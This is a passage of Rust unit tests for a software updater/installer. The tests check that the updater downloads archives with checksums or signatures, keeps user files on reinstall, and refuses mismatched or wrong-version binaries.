        assert_eq!(
            line_after(&fixture.live.join("cc-agent-host"), "FROM:").unwrap(),
            "release"
        );
        assert_eq!(
            ran.events
                .iter()
                .filter(|event| event.starts_with("download"))
                .count(),
            if cfg!(target_os = "macos") { 2 } else { 6 },
            "macOS fetches the agent host archive with its checksum; Linux fetches \
             the release's own core archive too, each with its signature: {:?}",
            ran.events
        );
        for smoke in ["probe live/codeconnect", "probe live/ccd"] {
            assert!(
                ran.events.iter().any(|event| event == smoke),
                "{smoke}: {:?}",
                ran.events
            );
        }
        assert_eq!(ran.events.last().map(String::as_str), Some("restart"));
        assert!(!crate::update_install::staging_dir(&fixture.root).exists());
        assert!(!fixture.root.join("update.work").exists());
    }

    /// Over an existing install — the installer's `--reinstall` — the same
    /// exchange keeps what the user put in `bin`.
    #[test]
    fn a_reinstall_keeps_what_the_release_does_not_ship() {
        let fixture = rig(&running(), ["aaaaaaaaaaaa"; 2]);
        let ran = install_staged(&fixture, Faults::default());
        assert!(ran.outcome.is_ok(), "{:?}", ran.outcome);
        assert_eq!(
            snapshot(&fixture.live)["stranger.txt"],
            b"not ours to judge"
        );
        assert_eq!(
            line_after(&fixture.live.join("cc-agent-host"), "FROM:").unwrap(),
            "release"
        );
    }

    /// The installer verified these binaries itself; they are proven again
    /// here by the same rules `update` applies, and a set that fails them is
    /// refused with nothing installed.
    #[cfg(target_os = "macos")]
    #[test]
    fn a_handed_over_binary_that_fails_the_updaters_rules_is_refused() {
        let fixture = rig(&running(), ["aaaaaaaaaaaa"; 2]);
        std::fs::remove_dir_all(&fixture.live).unwrap();
        let from = fixture
            .root
            .join("fixtures")
            .join(format!("codeconnect-{}", running()));
        place_binary(
            &from.join("ccd"),
            fixture_binary("ccd", &running(), "dddddddddddd", false),
        );
        let ran = install_staged(&fixture, Faults::default());
        let said = ran.outcome.unwrap_err().to_string();
        assert!(said.contains("mixes builds"), "{said}");
        assert!(
            !fixture.live.exists() || snapshot(&fixture.live).is_empty(),
            "nothing was installed"
        );
        assert!(!ran.events.contains(&"restart".to_string()));
    }

    #[test]
    fn the_installer_refuses_a_release_that_is_not_its_own() {
        let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        let from = fixture
            .root
            .join("fixtures")
            .join(format!("codeconnect-{}", newer()));
        let before = snapshot(&fixture.live);
        let ran = run_entry(&fixture, Faults::default(), |root, deps| {
            install_staged_at(root, &from, &running(), deps)
        });
        let said = ran.outcome.unwrap_err().to_string();
        assert!(said.contains("answered with"), "{said}");
        assert_eq!(ran.events, vec!["fetch".to_string()]);
        assert_eq!(snapshot(&fixture.live), before);
    }
}
